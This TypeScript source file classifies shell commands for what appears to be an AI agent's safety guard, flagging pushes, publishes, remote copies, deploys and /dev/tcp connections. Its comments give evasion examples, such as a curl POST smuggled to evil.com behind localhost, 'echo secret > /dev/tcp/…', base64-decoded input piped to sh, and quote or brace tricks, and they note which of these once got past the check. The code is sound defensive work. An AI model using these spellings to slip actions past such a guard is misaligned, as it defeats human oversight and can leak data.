import { expandBraceLists } from "./shellBraces";
import { isCurlMutation, LOOPBACK_HOST_PATTERN, setsForeignProxy } from "./shellCurl";
import { gitSubcommandAt, programAt, programName, splitShellSegments, tokenizeSegment } from "./shellWords";

/**
 * Single-source Redline 2 shell outward-mutation classifier shared by Pi's native `bash` / `powershell`
 * tools (`apps/desktop/src/main/safety/redlines.ts`) and `@jinn/pi-ext-terminal`.
 *
 * Evaluates compound commands part by part so `curl http://localhost && git push` or
 * `curl -X POST http://localhost:80@evil.com` can never smuggle an outward mutation past the
 * localhost-curl exemption.
 *
 * This is a list of spellings read off the command's text, not a boundary: variable expansion,
 * decoding into a shell (`… | base64 -d | sh`) and programs not named here are not covered.
 */

/** `--help`, `-h`, `--dry-run` and `-n` say how a push goes or rehearse it; nothing leaves. */
const GIT_REHEARSAL = new Set(["--help", "-h", "--dry-run", "-n"]);

/**
 * What git is asked to do that leaves: a push under its other names, and the two that send what
 * was committed on (`send-email`, `imap-send`; the latter until 2026-12-14 was not named).
 */
function gitSends(tokens: readonly string[], at: number): boolean {
  const where = gitSubcommandAt(tokens, at);
  if (where < 0) return false;
  const asked = tokens[where]!;
  const rest = tokens.slice(where + 1);
  // Only as whole words: `-o 'note --help'` and `--receive-pack='… --dry-run'` pass a note and a program.
  if (rest.some((word) => GIT_REHEARSAL.has(word) || word.startsWith("--dry-run="))) return false;
  if (asked === "push" || asked === "send-email" || asked === "imap-send") return true;
  // `git lfs push` and `git svn dcommit` name what leaves one word further in.
  return (asked === "lfs" && rest.includes("push")) || (asked === "svn" && rest.includes("dcommit"));
}

/**
 * `publish` under any flag it is written behind (`pnpm -r publish`, `npm --access public publish`,
 * `yarn npm publish`). `--dry-run`, `--help` and `-h` send nothing; nor does asking about it
 * (`npm help publish`, until 2026-12-14 asked as a publish). Only `help` right behind the program
 * is that: behind a flag it is a workspace's name (`npm -w help publish` publishes that one).
 */
function publishes(rest: readonly string[]): boolean {
  if (rest[0] === "help") return false;
  return rest.includes("publish") && !rest.some((word) => word === "--dry-run" || word === "--help" || word === "-h");
}

/**
 * What gh has a name for that changes things on GitHub, and — of those — what only reads. Any
 * other request of those asks. Until 2026-12-14 a short list of verbs was read (`create`, `merge`,
 * `comment` …) and `gh release upload`, `gh pr edit`, `gh secret set`, `gh workflow run` did not ask.
 */
const GH_READS: ReadonlyMap<string, readonly string[]> = new Map<string, readonly string[]>([
  ["pr", ["checkout", "checks", "diff", "list", "status", "view"]],
  ["issue", ["list", "status", "view"]],
  ["repo", ["clone", "gitignore", "license", "list", "read-dir", "read-file", "set-default", "view"]],
  ["release", ["download", "list", "verify", "verify-asset", "view"]],
  ["gist", ["clone", "list", "view"]],
  ["secret", ["list"]],
  ["variable", ["get", "list"]],
  ["workflow", ["list", "view"]],
  ["run", ["download", "list", "view", "watch"]],
  ["label", ["list"]],
  ["project", ["field-list", "item-list", "list", "view"]],
  ["cache", ["list"]],
  ["gpg-key", ["list"]],
  ["ssh-key", ["list"]],
  ["codespace", ["code", "jupyter", "list", "logs", "ports", "view"]],
]);

/** The rest of what gh has a name for reads, or works on this machine. */
const GH_QUIET = new Set([
  "actions", "agent-task", "alias", "api", "attestation", "auth", "browse", "co", "completion", "config", "copilot", "discussion",
  "environment", "exit-codes", "extension", "formatting", "help", "licenses", "mintty", "org", "preview", "reference",
  "ruleset", "search", "skill", "status", "telemetry",
]);

/** `gh api` with a request that writes: a verb other than a reading one, a field, or a file of fields. */
function ghApiWrites(rest: readonly string[]): boolean {
  const text = rest.join(" ");
  return (
    /(?:^|\s)(?:-X|--method)\s*=?\s*(?:POST|PUT|DELETE|PATCH)\b/i.test(text) ||
    /(?:^|\s)-[fF](?:\s|$)/.test(text) ||
    /(?:^|\s)--(?:field|raw-field|input)(?:=|\s|$)/i.test(text)
  );
}

function ghChanges(rest: readonly string[]): boolean {
  // Flags may stand in front of the name, and may carry a value of their own (`--repo o/r`).
  const at = rest.findIndex((word) => !word.startsWith("-") && (GH_READS.has(word) || GH_QUIET.has(word)));
  if (at < 0) return false;
  const noun = rest[at]!;
  if (noun === "api") return ghApiWrites(rest.slice(at + 1));
  const reads = GH_READS.get(noun);
  if (reads === undefined) return false;
  const verb = rest.slice(at + 1).find((word) => !word.startsWith("-"));
  return verb !== undefined && !reads.includes(verb);
}

/** wget's request that carries something, or names a verb that is not a reading one. */
const WGET_BODY = /--(?:post-data|post-file|body-data|body-file)(?:=|\s|$)|--method\s*=?\s*(?!GET\b)\S+/i;

/** rsync's options whose value is written in the next word, and may look like an address (`--exclude 'a:b'`). */
const RSYNC_OPTIONS_WITH_VALUE = new Set([
  "-M", "-e", "-f", "--backup-dir", "--chmod", "--compare-dest", "--copy-dest", "--exclude", "--exclude-from", "--files-from",
  "--filter", "--groupmap", "--iconv", "--include", "--include-from", "--link-dest", "--max-size", "--min-size",
  "--only-write-batch", "--out-format", "--password-file", "--read-batch", "--remote-option", "--rsh", "--rsync-path",
  "--suffix", "--temp-dir", "--usermap", "--write-batch",
]);

/** Another machine's address, as rsync writes it: `host:path`, `host::path`, `user@host:path`, `[host]:path`, or a URL. */
const RSYNC_REMOTE = /^(?:[a-z][a-z0-9+.-]*:\/\/(?:[^@/]+@)?(\[[^\]]+\]|[^/:?#]+)|(?:(?:[^\s/:@]+)@)?(\[[0-9A-Fa-f:.]+\]|[^\s/:@]+)::?)/i;
const IS_LOOPBACK_HOST = new RegExp(`^(?:${LOOPBACK_HOST_PATTERN})$`, "i");

/** A copy to or from another machine, with or without a user name before it (`host:path` is rsync's own reading of a remote copy). */
function rsyncSends(rest: readonly string[]): boolean {
  for (let i = 0; i < rest.length; i += 1) {
    const word = rest[i]!;
    if (word.startsWith("-")) {
      if (RSYNC_OPTIONS_WITH_VALUE.has(word.split("=")[0]!) && !word.includes("=")) i += 1;
      continue;
    }
    const host = RSYNC_REMOTE.exec(word);
    if (host !== null && !IS_LOOPBACK_HOST.test(host[1] ?? host[2] ?? "")) return true;
  }
  return false;
}

/**
 * What a program does that cannot be taken back, read from the words it is given. Called for the
 * word that names the program — the first word of a command, or the one a launcher names
 * (`sudo -u www git push`, `xargs -n1 docker push`, `find … -exec scp …`) — never for a word some
 * other program was given (`cat docs/scp-setup.md`, `docker compose restart sftp`). Until 2026-12-14
 * these were read as bare words anywhere in a part.
 */
function isOutwardProgram(tokens: readonly string[]): boolean {
  const at = programAt(tokens);
  if (at < 0) return false;
  const rest = tokens.slice(at + 1);
  switch (programName(tokens[at]!)) {
    case "git":
      return gitSends(tokens, at);
    case "git-push":
    case "scp":
    case "sftp":
    case "sendmail":
      return true;
    case "npm":
    case "pnpm":
    case "yarn":
      return publishes(rest);
    case "docker":
      // `docker push`, `docker image|manifest push`, `docker compose push`, and a build that pushes (`--push`).
      return rest.some((word) => word === "push" || word === "--push");
    case "gh":
      return ghChanges(rest);
    case "wget":
      return WGET_BODY.test(rest.join(" "));
    case "rsync":
      return rsyncSends(rest);
    case "vercel":
    case "netlify":
    case "fly":
    case "flyctl":
      // With no subcommand vercel deploys, and `--prod` says to where.
      return rest.includes("deploy") || rest.includes("--prod");
    default:
      return false;
  }
}

/**
 * The same names said in the text of a command, for the words the cutting above does not reach on
 * its own — a command written inside a substitution inside a reader inside an assignment
 * (`X=$(echo "$(git push)")`). A word a program was only given is cut out of the text first
 * (`git commit -m "how git push works"`).
 */
const SAID_IN_TEXT: readonly RegExp[] = [
  /\bgit\b(?:\s+(?:-[Cc]\s+\S+|--git-dir(?:=\S+|\s+\S+)|--work-tree(?:=\S+|\s+\S+)|-\S+))*\s+push\b(?![^|;&\n]*\s--(?:help|dry-run)\b|\s+-h\b)/i,
  /\bgit\s+(?:lfs\s+push|svn\s+dcommit|send-email|imap-send)\b/i,
  /\b(?:npm|pnpm|yarn)\s+publish\b(?![^|;&\n]*\s--(?:dry-run|help)\b|\s+-h\b)/i,
  /\b(?:vercel|netlify|fly|flyctl)\s+deploy\b/i,
  /\bvercel\b[^|;&\n]*\s--prod\b/i,
];

/**
 * A connection the shell opens by itself, to another machine. It is the shell's whatever program
 * the words name, so it is read in every part, a reader's too (`echo secret > /dev/tcp/…`). Over
 * UDP too, and with the quotes off: `/dev/tc""p/host/port` is one word to the shell.
 */
const SHELL_CONNECTION = new RegExp(`/dev/(?:tcp|udp)/(?!${LOOPBACK_HOST_PATTERN}/)`, "i");

/** Quotes come off once for the shell that reads the part, and once more per shell it starts. */
const MAX_UNQUOTE_PASSES = 4;

/**
 * The forms one part is read in: as written, then with quotes taken off until that changes
 * nothing more. A quote inside a word (`g'it'`), around one (`"git"`) or around a flag (`-X 'POST'`)
 * means nothing to a shell, so it must mean nothing here either. Until 2026-12-13 the patterns read
 * the command with its quotes in and every one of those went through unasked.
 */
function segmentForms(segment: string): readonly string[] {
  const forms = [segment];
  let current = segment;
  for (let pass = 1; pass < MAX_UNQUOTE_PASSES; pass += 1) {
    const next = tokenizeSegment(current).filter(Boolean).join(" ");
    if (next === current) break;
    forms.push(next);
    current = next;
  }
  return forms;
}

/** True when any part of `command` performs an irreversible outward mutation. */
export function isOutwardShellCommand(command: string): boolean {
  const trimmed = command.trim();
  if (!trimmed) return false;
  const parts = splitShellSegments(trimmed);
  // A proxy that is not this machine's, set anywhere in the command (`export https_proxy=…; curl …`).
  // Until 2026-12-14 one written in an earlier part of the command was not seen.
  const proxyEarlier = parts.some((part) => setsForeignProxy(tokenizeSegment(part.raw)));
  for (const part of parts) {
    const text = part.read ?? part.raw;
    if (segmentForms(text).some((form) => SHELL_CONNECTION.test(form))) return true;
    // What a reader is given never runs; what ran inside it is a part of its own.
    if (!part.said) continue;
    // The shell expands the brace lists in a part before it names the program: `g{it,XX} push` runs
    // `git push`, whatever stands in front of it. Until 2026-12-14 only the first word after a
    // wrapper was looked at for braces, so `sudo -u www g{it,XX} push` was not read at all.
    const expanded = expandBraceLists(text);
    // More forms than a command's words could sensibly be meant to produce: only fail-closed when
    // braces could alter the program/wrapper token itself or the raw command already looks outward.
    if (expanded.length === 0) {
      const rawTokens = tokenizeSegment(text);
      const rawForms = segmentForms(text);
      if (isOutwardProgram(rawTokens) || rawForms.some((read) => SAID_IN_TEXT.some((pattern) => pattern.test(read))) || isCurlMutation(rawForms, proxyEarlier)) {
        return true;
      }
      // If the program token (or any leading env/wrapper token before path args) contains braces, fail closed.
      const programToken = rawTokens.find((tok) => !/^[A-Za-z_]\w*=/.test(tok)) ?? "";
      if (programToken.includes("{") || programToken.includes("}")) return true;
      continue;
    }
    for (const form of expanded) {
      const forms = segmentForms(form);
      if (isOutwardProgram(tokenizeSegment(form)) || forms.some((read) => SAID_IN_TEXT.some((pattern) => pattern.test(read)))) return true;
      if (isCurlMutation(forms, proxyEarlier)) return true;
    }
  }
  return false;
}
